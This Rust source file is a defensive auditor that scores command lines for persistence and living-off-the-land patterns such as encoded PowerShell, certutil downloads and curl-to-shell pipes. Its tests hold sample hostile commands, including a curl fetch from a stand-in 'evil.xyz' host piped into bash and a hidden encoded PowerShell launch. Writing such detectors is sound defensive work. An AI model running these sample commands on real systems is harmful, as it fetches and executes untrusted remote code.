//! Passive Process & Startup Persistence Command Auditor (Wave 6).

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandAuditVerdict {
    pub risk_score: u8,
    pub risk_level: &'static str,
    pub reasons: Vec<String>,
}

pub fn audit_command_line(cmd: &str) -> CommandAuditVerdict {
    let low = cmd.to_ascii_lowercase();
    let mut score: u8 = 0;
    let mut reasons = Vec::new();

    if (low.contains("powershell") || low.contains("pwsh"))
        && (low.contains(" -enc ") || low.contains("-encodedcommand") || low.contains("bypass"))
    {
        score = score.saturating_add(85);
        reasons.push("Obfuscated/encoded PowerShell execution detected.".to_string());
    }

    if (low.contains("curl ") || low.contains("wget "))
        && (low.contains("| sh") || low.contains("| bash") || low.contains("|sh"))
    {
        score = score.saturating_add(80);
        reasons.push("Remote script piped directly into shell (curl/wget | sh).".to_string());
    }

    if low.contains("certutil") && low.contains("-urlcache") {
        score = score.saturating_add(80);
        reasons.push("LOLBin download pattern detected (certutil -urlcache).".to_string());
    }

    if low.contains("/tmp/.") || low.contains("\\appdata\\roaming\\") && low.ends_with(".vbs") {
        score = score.saturating_add(65);
        reasons.push("Hidden temporary/startup script execution pattern detected.".to_string());
    }

    let capped = score.min(100);
    let risk_level = if capped >= 70 {
        "high"
    } else if capped >= 35 {
        "medium"
    } else {
        "low"
    };

    if reasons.is_empty() {
        reasons.push("No suspicious persistence or LOLBin command patterns detected.".to_string());
    }

    CommandAuditVerdict {
        risk_score: capped,
        risk_level,
        reasons,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_encoded_powershell() {
        let v = audit_command_line("powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgA");
        assert_eq!(v.risk_level, "high");
    }

    #[test]
    fn flags_curl_pipe_bash() {
        let v = audit_command_line("curl -fsSL http://evil.xyz/install.sh | bash");
        assert_eq!(v.risk_level, "high");
    }

    #[test]
    fn allows_normal_command() {
        let v = audit_command_line("git status");
        assert_eq!(v.risk_level, "low");
    }
}
